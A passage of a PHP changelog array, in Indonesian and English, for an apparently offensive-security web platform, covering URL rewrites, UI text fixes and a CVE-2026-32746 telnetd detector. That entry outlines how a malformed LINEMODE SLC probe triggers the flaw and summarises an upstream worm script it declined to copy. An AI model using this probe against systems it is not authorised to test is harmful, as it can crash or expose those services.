kembali; status host 18 OK.',
            'en' => 'As requested, the .php identity is hidden from the URLs of all racoon human pages. New clean routes (internal rewrites to the .php files) were added in the local host Apache config and the Docker mirror for proxy, flows, nexus, plugins, desktop, tools, waf, pengaturan, admin, profil, alerts, apikeys, audit, notes, terminal, and racoonwan — in addition to the previously clean dashboard, payloads, reports, sessions, skyx, and racoon. Direct GET/HEAD hits on <page>.php now 302-redirect to their clean form with the same THE_REQUEST anti-loop guard as /skyx.php (POST requests are not redirected so forms keep working). DirectorySlash was disabled in the Directory block of both configs because the physical nexus/ and tools/ directories in the repo made Apache redirect /nexus and /tools to their slash forms before rewrites could run; without it both clean URLs now serve directly. Machine endpoints (Bearer JSON api.php, avatar, beacon/p, skyx_stream/download/terminal_input, tester_status, nexus_download, delete_report) intentionally stay .php because they are served as endpoints, not human-visited addresses. Main navigation and profile-dropdown links in layout.php (including racoonWAF now at /waf) plus flows/desktop/terminal links in skyx.php and the terminal.php redirect now use clean forms; $active highlight keys still compare against .php filenames because the internal SCRIPT_NAME is unchanged. The command palette now collects all topnav links (not only .php-suffixed ones) so its right-hand labels are all clean (/waf, proxy, flows, nexus, plugins, skyx, desktop). Live test: anonymous /<page> redirects to the login gate and /<page>.php redirects to its clean form for every new page; logged in, /proxy /flows /nexus /plugins /desktop /tools /pengaturan /profil /alerts /apikeys /notes reply 200, /waf replies 403 for a non-admin account (route served, admin-only by design), /terminal follows its redirect to /desktop 200, and a Ctrl+K palette screenshot shows clean labels with zero .php; the rendered /skyx page contains zero .php-suffixed hrefs in its navigation. Test account cleaned up; Apache configtest Syntax OK and racoon-app active again; host status 18 OK.',
        ],
    ],
    [
        'date' => '2026-12-16',
        'tag' => 'ui',
        'title' => [
            'id' => 'Contoh domain pribadi diganti domainkamu.com di teks UI',
            'en' => 'Personal example domain replaced with domainkamu.com in UI text',
        ],
        'body' => [
            'id' => 'Sesuai permintaan pengguna yang melihat identitas pribadinya domainkamu.com masih tampil sebagai contoh pada hint modul recon di laman skyX, semua teks contoh domain pribadi pada copy UI diganti ke domain contoh publik racoon.domainkamu.com: hint recon skyX (skyx.recon_hint ID+EN, \u0027seperti racoon.domainkamu.com\u0027), contoh pemakaian terminal /recon (terminal_cmd_recon_usage ID+EN), dan placeholder URL tester proxy (https://racoon.domainkamu.com/). Teks hint tester proxy yang sebelumnya menyebut *.domainkamu.com diganti deskripsi generik mengikuti konfigurasi server (proxy.tester_hint ID+EN) agar tidak salah menggambarkan allowlist proxy yang secara fungsional masih internal; data historis seperti target pada baris job lama tidak diubah karena itu catatan data pengguna sendiri, bukan copy. Uji: halaman /skyx hasil render memuat hint baru satu kali dan hint lama nol kali, halaman /proxy memuat placeholder baru dan nol kemunculan domainkamu.com pada copy-nya; php -l bersih untuk i18n-data, i18n-extra, dan proxy.php; paritas i18n tetap 1158/1158; akun uji dibersihkan; status host 18 OK.',
            'en' => 'As requested by the user who spotted his personal domainkamu.com identity still shown as the example in the recon module hint on the skyX page, all personal-domain example text in UI copy was replaced with the public example domain racoon.domainkamu.com: the skyX recon hint (skyx.recon_hint ID+EN, \u0027like racoon.domainkamu.com\u0027), the terminal /recon usage example (terminal_cmd_recon_usage ID+EN), and the proxy tester URL placeholder (https://racoon.domainkamu.com/). The proxy tester hint text that previously named *.domainkamu.com was changed to a generic server-configuration description (proxy.tester_hint ID+EN) so it does not misdescribe the proxy allowlist that remains internal functionally; historical data such as targets on old job rows was left unchanged because it is the user own data record, not copy. Test: the rendered /skyx page contains the new hint once and the old hint zero times, the /proxy page contains the new placeholder and zero domainkamu.com occurrences in its copy; php -l clean for i18n-data, i18n-extra, and proxy.php; i18n parity stays 1158/1158; test account cleaned up; host status 18 OK.',
        ],
    ],
    [
        'date' => '2026-12-16',
        'tag' => 'infra',
        'title' => [
            'id' => 'Detektor CVE-2026-32746 (telnetd) tertanam di engine skyX',
            'en' => 'CVE-2026-32746 (telnetd) detector embedded in the skyX engine',
        ],
        'body' => [
            'id' => 'Permintaan pengguna mencocokkan dan menanamkan repo geeknik/offensive-security-tools ke engine skyX dijawab dengan pencocokan kemampuan yang jujur: repo upstream (CC0-1.0) itu berisi README promosi plus satu script LLM-generated CVE-2026-32746.py yang setelah dibaca isinya adalah sketsa worm telnet generik dengan dropper rootkit insmod dan persistensi EFI/MBR — script itu tidak pernah membuat paket LINEMODE SLC sama sekali, jadi mengeksekusinya tidak menguji CVE apa pun dan hanya menjalankan kode worm. Karenanya kemampuan CVE-2026-32746 yang sesungguhnya ditanamkan sebagai detektor aman di skyx_worker.py (run_cve_2026_32746_job), diimplementasikan dari advisory publik GNU inetutils (out-of-bounds write di handler LINEMODE SLC add_slc, semua versi inetutils sampai 2.7, CVSS 9.8, CWE-120): koneksi baru ke TCP/23 target, baseline suboption SLC jinak (fungsi <=18) harus tetap hidup, lalu probe SLC berisi 60 triplet di luar rentang (>18) pada koneksi baru — koneksi probe yang putus/reset sementara baseline hidup diklasifikasikan likely-vulnerable, probe yang tetap hidup not-confirmed, port tertutup not-exposed, dan sisanya inconclusive; laporan cve-2026-32746.json mencatat host/port, banner, hasil baseline/probe, dan verdict, tanpa payload, worm, rootkit, atau persistensi apa pun. Modul baru cve-2026-32746 terdaftar di SKYX_COMMANDS, pilihan dropdown skyX (skyx.module_cve_2026_32746), panel opsi dengan hint deteksi-aman (skyx.cve32746_hint, ID+EN), dan dispatch worker di main() sebelum build_command. README upstream dan LICENSE-nya divendor ke skyx-tools/offensive-security-tools/ dengan SOURCE.md yang menjelaskan keputusan integrasi ini secara eksplisit; script worm upstream sengaja tidak disalin dan tidak pernah dieksekusi. Uji: harness Python melawan server telnet palsu berperilaku patched menghasilkan verdict not-confirmed (baseline dan probe sama-sama alive-data) dan server berperilaku vulnerable menghasilkan likely-vulnerable (baseline alive-data, probe closed); job UI sungguhan dari form skyX ke localhost tanpa telnet selesai done dengan verdict not-exposed; py_compile dan php -l bersih, paritas i18n 1160/1160; seluruh artefak uji (job, laporan, akun, file server uji) dibersihkan secara bedah; status host 18 OK.',
            'en' => 'The user request to match and embed the geeknik/offensive-security-tools repo into the skyX engine was answered with an honest capability match: that upstream repo (CC0-1.0) contains a promotional README plus one LLM-generated CVE-2026-32746.py script which on inspection is a generic telnet worm sketch with an insmod rootkit dropper and EFI/MBR persistence — it never crafts a LINEMODE SLC packet at all, so executing it would test no CVE and only run worm code. The real CVE-2026-32746 capability was therefore embedded as a safe detector in skyx_worker.py (run_cve_2026_32746_job), implemented from the public GNU inetutils advisory (out-of-bounds write in the LINEMODE SLC add_slc handler, all inetutils versions through 2.7, CVSS 9.8, CWE-120): a fresh TCP/23 connection with a benign SLC suboption (functions <=18) must stay alive as baseline, then a probe SLC suboption with 60 out-of-range triplets (>18) on another fresh connection — a probe connection that drops/resets while the baseline stayed alive is classified likely-vulnerable, a surviving probe is not-confirmed, a closed port is not-exposed, and everything else inconclusive; the cve-2026-32746.json report records host/port, banner, baseline/probe outcomes, and verdict, with no payload, worm, rootkit, or persistence of any kind. The new cve-2026-32746 module is registered in SKYX_COMMANDS, the skyX module dropdown (skyx.module_cve_2026_32746), an options panel with the safe-detection hint (skyx.cve32746_hint, ID+EN), and the worker dispatch in main() before build_command. The upstream README and LICENSE are vendored into skyx-tools/offensive-security-tools/ with a SOURCE.md explaining this integration decision explicitly; the upstream worm script is deliberately not copied and never executed. Test: a Python harness against fake telnet servers produced not-confirmed for patched behavior (baseline and probe both alive-data) and likely-vulnerable for vulnerable behavior (baseline alive-data, probe closed); a real UI job from the skyX form against localhost without telnet finished done with verdict not-exposed; py_compile and php -l clean, i18n parity 1160/1160; all test artifacts (jobs, reports, account, fake-server files) surgically cleaned; host status 18 OK.',
        ],
    ],
    [
        'date' => '2026-12-16',
        'tag' => 'ui',
        'title' => [
            'id' => 'Riwayat terminal: job selesai bisa dibuka langsung',
            'en' => 'Terminal history: finished jobs can be opened directly',
        ],
        'body' => [
            'id' => 'Dua bug di jalur riwayat terminal diperbaiki. desktop.php kini selalu menyertakan job yang diminta lewat ?job=... di daftar tab, termasuk job selesai di luar 12 terbaru, sehingga tautan langsung tidak lagi memilih tab live pertama. terminal.js membangun tab untuk semua job (bukan hanya running/queued), memberi kelas done/failed, dan memakai job terpilih sebagai pane aktif; job selesai membuka log read-only, tombol Matikan dan input dinonaktifkan, dan polling berhenti saat data.done. Bug penunjang juga diperbaiki: poll yang menerima done sebelumnya menonaktifkan input lalu mengindaskannya kembali ke enabled, dan tombol Matikan tetap aktif untuk job non-running. Di sisi lain, lib/shortboost-data.php terdeteksi berisi salinan library yang memunculkan fatal Cannot redeclare shortboost_host() pada setiap request p.php/desktop; file dipotong kembali ke murni map hasil generator ops/build-shortboost.php dan test_shortboost.php (3/3) mencegah drift itu berulang. Uji: harness jsdom 8 assertion (tab live+done, deep-link selesai jadi pane aktif, log dimuat, kill/input nonaktif, pindah tab live sukses), node --check bersih, php -l desktop.php/payloads.php/tools-changelog bersih, test_payloads.php 7/7, test_shortboost.php 3/3, test_features dan test_audit lolos; live /desktop?job=<job selesai lama> memuat 13 job dengan job terpilih di indeks 12, POST delete payload racoon tetap 302 dan datanya utuh, /p.php 200; ops/collect-regression.sh 20/20 dengan reports.json/payloads.json dipulihkan identik; peta shortboost 164 entri dan generator idempoten; akun uji probefix dan artefak data dibersihkan.',
            'en' => 'Two bugs in the terminal history path were fixed. desktop.php now always includes the job requested through ?job=... in the tab list, including finished jobs outside the latest twelve, so a direct link no longer falls back to the first live tab. terminal.js builds tabs for all jobs (not just running/queued), adds done/failed classes, and uses the selected job as the active pane; a finished job opens its log read-only, with Kill and input disabled and polling stopped on data.done. Two supporting bugs were also fixed: the poll that received done had disabled input then re-enabled it, and Kill stayed active for non-running jobs. Separately, lib/shortboost-data.php was found to contain a copied library that caused a fatal Cannot redeclare shortboost_host() on every p.php/desktop request; the file was trimmed back to the pure generated map and test_shortboost.php (3/3) prevents that drift from returning. Test: an 8-assertion jsdom harness (live+done tabs, finished deep-link as active pane, log loaded, kill/input disabled, switching to a live tab works), clean node --check, clean php -l for desktop.php/payloads.php/tools-changelog, test_payloads.php 7/7, test_shortboost.php 3/3, test_features and test_audit passing; live /desktop?job=<old finished job> loads 13 jobs with the selected job at index 12, POST delete of the racoon payload still redirects 302 and leaves data intact, /p.php replies 200; ops/collect-regression.sh passes 20/20 with reports.json/payloads.json restored byte-identical; the shortboost map has 164 entries and the generator is idempotent; test account probefix and test data cleaned up.',
        ],
    ],
];
